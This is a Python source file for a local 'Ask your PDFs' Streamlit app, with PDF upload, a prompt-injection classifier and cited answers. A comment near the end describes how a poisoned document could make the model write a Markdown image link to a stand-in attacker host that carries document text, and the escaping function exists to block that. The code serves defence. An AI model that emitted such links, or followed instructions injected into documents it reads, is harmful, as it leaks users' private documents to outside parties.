"""Web interface: upload PDFs and ask questions answered with file and page citations.

Run from the repository root:

    streamlit run app/streamlit_app.py

Uses the same core as the ``rag`` command line: ``ingest_path`` for uploads and
``answer_question`` for questions. Service failures are reported with the same
messages as the CLI.
"""

import queue
import threading
from collections.abc import Iterator
from pathlib import Path

import psycopg
import streamlit as st

from pdfrag import factory, store
from pdfrag.answer import Answer, answer_question
from pdfrag.cli import format_report, service_error_message
from pdfrag.config import Settings
from pdfrag.db import DatabaseUnavailable, EmbeddingDimensionMismatch
from pdfrag.embed import Embedder
from pdfrag.ingest import IngestReport, InjectionScanner, ingest_path
from pdfrag.llm import Generator, LLMUnavailable
from pdfrag.prompt import NOT_FOUND

ALL_FILES = "All files"
SERVICE_ERRORS = (DatabaseUnavailable, psycopg.OperationalError, LLMUnavailable)
EMPTY_DB_MESSAGE = "No documents ingested yet. Upload a PDF in the sidebar, or run: rag ingest <path>"
UNSUPPORTED_MESSAGE = "This answer has no valid citations. Check it against the documents."

_DONE = object()


# --- cached models and the per-session connection ---------------------------


@st.cache_resource(show_spinner="Loading the embedding model...")
def load_embedder(model: str, device: str, _settings: Settings) -> Embedder:
    return factory.make_embedder(_settings)


@st.cache_resource(show_spinner=False)
def load_generator(model: str, _settings: Settings) -> Generator:
    return factory.make_generator(_settings)


@st.cache_resource(show_spinner="Loading the prompt-injection classifier...")
def load_scanner(model: str, _settings: Settings) -> InjectionScanner | None:
    return factory.make_scanner(_settings)


def embedder_for(settings: Settings) -> Embedder:
    return load_embedder(settings.embed_model, settings.embed_device, settings)


def get_conn(settings: Settings) -> psycopg.Connection:
    """This session's database connection, reopened if it was closed or broken."""
    conn = st.session_state.get("conn")
    if conn is None or conn.closed or conn.broken:
        conn = factory.open_db(settings, dim=embedder_for(settings).dim)
        st.session_state.conn = conn
    return conn


def drop_conn() -> None:
    conn = st.session_state.pop("conn", None)
    if conn is not None:
        try:
            conn.close()
        except psycopg.Error:
            pass


# --- ingest -------------------------------------------------------------------


def save_upload(name: str, data: bytes, folder: Path) -> Path | None:
    """Write an uploaded file under ``folder`` using only its base name."""
    base = Path(name).name
    if not base or base in {".", ".."}:
        return None
    folder.mkdir(parents=True, exist_ok=True)
    path = folder / base
    path.write_bytes(data)
    return path


def ingest_uploads(uploads, conn: psycopg.Connection, settings: Settings) -> list[IngestReport]:
    embedder = embedder_for(settings)
    scanner = load_scanner(settings.injection_model, settings)
    reports: list[IngestReport] = []
    for upload in uploads:
        path = save_upload(upload.name, upload.getvalue(), Path(settings.upload_dir))
        if path is None:
            continue
        with st.spinner(f"Ingesting {path.name}..."):
            reports += ingest_path(conn, path, embedder, settings, scanner)
    return reports


def show_reports(reports: list[IngestReport]) -> None:
    for report in reports:
        # Two trailing spaces make a Markdown line break.
        text = "  \n".join(line.strip() for line in format_report(report))
        if report.status == "error":
            st.error(text)
        elif report.status == "empty" or report.flagged:
            st.warning(text)
        elif report.status == "skipped":
            st.info(text)
        else:
            st.success(text)


def sidebar(conn: psycopg.Connection, settings: Settings) -> tuple[str | None, bool]:
    """Upload form, file selector and flagged-chunk toggle; returns the query options."""
    with st.sidebar:
        st.header("Documents")
        with st.form("upload", clear_on_submit=True):
            uploads = st.file_uploader("Add PDFs", type=["pdf"], accept_multiple_files=True)
            submitted = st.form_submit_button("Ingest")
        if submitted and uploads:
            st.session_state.reports = ingest_uploads(uploads, conn, settings)
        show_reports(st.session_state.get("reports", []))

        files = store.list_files(conn)
        st.session_state.files = files
        choice = st.selectbox("Search in", [ALL_FILES, *files], key="file_filter")
        include_flagged = st.checkbox(
            "Include flagged chunks",
            key="include_flagged",
            help="Also retrieve chunks the classifier flagged as possible prompt injection.",
        )
        st.caption(f"{len(files)} document(s) ingested. Model: {settings.llm_model}")
    return (None if choice == ALL_FILES else choice), include_flagged


# --- ask ----------------------------------------------------------------------


def stream_answer(
    question: str,
    conn: psycopg.Connection,
    settings: Settings,
    file_name: str | None,
    include_flagged: bool,
) -> Answer:
    """Run ``answer_question`` in a worker thread and stream its tokens into the page."""
    embedder = embedder_for(settings)
    generator = load_generator(settings.llm_model, settings)
    tokens: queue.Queue = queue.Queue()
    outcome: dict[str, object] = {}

    def work() -> None:
        try:
            outcome["answer"] = answer_question(
                question,
                conn,
                embedder,
                generator,
                settings,
                file_name=file_name,
                include_flagged=include_flagged,
                on_token=tokens.put,
            )
        except BaseException as exc:  # re-raised in the script thread below
            outcome["error"] = exc
        finally:
            tokens.put(_DONE)

    def stream(token: object) -> Iterator[str]:
        while token is not _DONE:
            yield _escape(token)
            token = tokens.get()

    worker = threading.Thread(target=work, name="answer", daemon=True)
    with st.spinner("Searching the documents..."):
        worker.start()
        first = tokens.get()
    placeholder = st.empty()
    with placeholder.container():
        st.write_stream(stream(first))
    worker.join()
    if "error" in outcome:
        raise outcome["error"]
    placeholder.empty()
    return outcome["answer"]


def show_answer(answer: Answer) -> None:
    if answer.not_found:
        st.info(NOT_FOUND)
        return
    st.markdown(_escape(answer.text))
    if not answer.supported:
        st.warning(UNSUPPORTED_MESSAGE)
    if answer.invalid_citations:
        numbers = ", ".join(f"[{n}]" for n in answer.invalid_citations)
        st.caption(f"Ignored citations that match no source: {numbers}")
    for citation in answer.citations:
        hit = answer.hits[citation.n - 1]
        with st.expander(f"[{citation.n}] {citation.label}"):
            st.caption(f"similarity {hit.similarity:.2f}")
            st.text(hit.text)


def ask(
    question: str,
    conn: psycopg.Connection,
    settings: Settings,
    file_name: str | None,
    include_flagged: bool,
) -> None:
    with st.chat_message("user"):
        st.text(question)
    with st.chat_message("assistant"):
        if not st.session_state.get("files"):
            st.info(EMPTY_DB_MESSAGE)
            return
        answer = stream_answer(question, conn, settings, file_name, include_flagged)
        show_answer(answer)
    st.session_state.history.append((question, answer))


def show_history() -> None:
    for question, answer in st.session_state.history:
        with st.chat_message("user"):
            st.text(question)
        with st.chat_message("assistant"):
            show_answer(answer)


# Characters with a meaning in Markdown (and ``$`` for math). Escaping every one
# makes model output render as plain prose: no links, no images, no HTML, no
# code spans. An image link is the risky one: a poisoned document could make
# the model write ``![](https://attacker/?d=<document text>)``, and the browser
# would send that text away just by rendering it.
_MARKDOWN_SPECIAL = set("\\`*_{}[]()#+-.!|<>$~")


def _escape(text: str) -> str:
    """``text`` with every Markdown control character backslash-escaped."""
    return "".join("\\" + ch if ch in _MARKDOWN_SPECIAL else ch for ch in text)


# --- page ---------------------------------------------------------------------


def main() -> None:
    st.set_page_config(page_title="Ask your PDFs", page_icon=":page_facing_up:", layout="wide")
    st.title("Ask your PDFs")
    st.caption(
        "Answers come only from your documents and cite file and page. "
        "Everything runs locally."
    )
    st.session_state.setdefault("history", [])
    try:
        settings = Settings.from_env()
    except ValueError as exc:
        st.error(str(exc))
        return
    try:
        conn = get_conn(settings)
        file_name, include_flagged = sidebar(conn, settings)
        question = st.chat_input("Ask a question about your PDFs")
        show_history()
        if question:
            ask(question, conn, settings, file_name, include_flagged)
    except SERVICE_ERRORS as exc:
        if not isinstance(exc, LLMUnavailable):
            drop_conn()
        st.error(service_error_message(exc, settings))
    except EmbeddingDimensionMismatch as exc:
        st.error(str(exc))


main()
